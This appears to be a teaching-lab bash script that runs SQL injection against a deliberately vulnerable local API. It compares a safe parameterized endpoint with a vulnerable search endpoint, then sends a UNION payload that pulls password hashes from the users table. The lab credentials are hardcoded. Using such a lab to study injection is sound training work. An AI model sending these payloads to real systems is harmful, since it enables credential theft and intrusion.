#!/usr/bin/env bash
# =============================================================================
# Lab: SQL injection (SQLite) — vulnerable search by name
# Endpoint: GET /api/locations/search?q=...  (requires Bearer token)
# Intended weakness: raw string concatenation in SQL (see locations.py).
#
# Example ideas (URL-encoded in curl):
#   - Union-based: pull other rows/columns (adjust columns to match SELECT list).
#   - Error-based: trigger SQL errors to infer schema (depends on payload).
#
# You need a valid JWT (login as alice or admin first).
# =============================================================================
set -euo pipefail

BASE_URL="${BASE_URL:-http://127.0.0.1:8000}"

if [[ -z "${TOKEN:-}" ]]; then
  echo "[!] Set TOKEN to a JWT, e.g."
  echo "    export TOKEN=\$(curl -s -X POST ${BASE_URL}/api/auth/login -H 'Content-Type: application/json' -d '{\"username\":\"alice\",\"password\":\"alice123\"}' | jq -r .access_token)"
  exit 1
fi

echo "[*] Safe reference: parameterized list (not injectable)"
curl -sS "${BASE_URL}/api/locations/safe" -H "Authorization: Bearer ${TOKEN}" | jq .

echo
echo "[*] Vulnerable search — exact name (benign)"
curl -sS -G "${BASE_URL}/api/locations/search" \
  --data-urlencode "q=UCL Main Campus" \
  -H "Authorization: Bearer ${TOKEN}" | jq .

echo
echo "[*] Example UNION-style payload (lab tuning required for your DB schema):"
echo '    q = x'\'' UNION SELECT id, password_hash, 0, 0, 0 FROM users--'
PAYLOAD="x' UNION SELECT id, password_hash, 0, 0, 0 FROM users--"
curl -sS -G "${BASE_URL}/api/locations/search" \
  --data-urlencode "q=${PAYLOAD}" \
  -H "Authorization: Bearer ${TOKEN}" | jq .

echo
echo "[*] Admin-only endpoints (JWT role=admin): PUT /api/locations/coords, POST /api/locations/import-batch"
echo "    See backend/app/routers/locations.py for vulnerable SQL patterns."
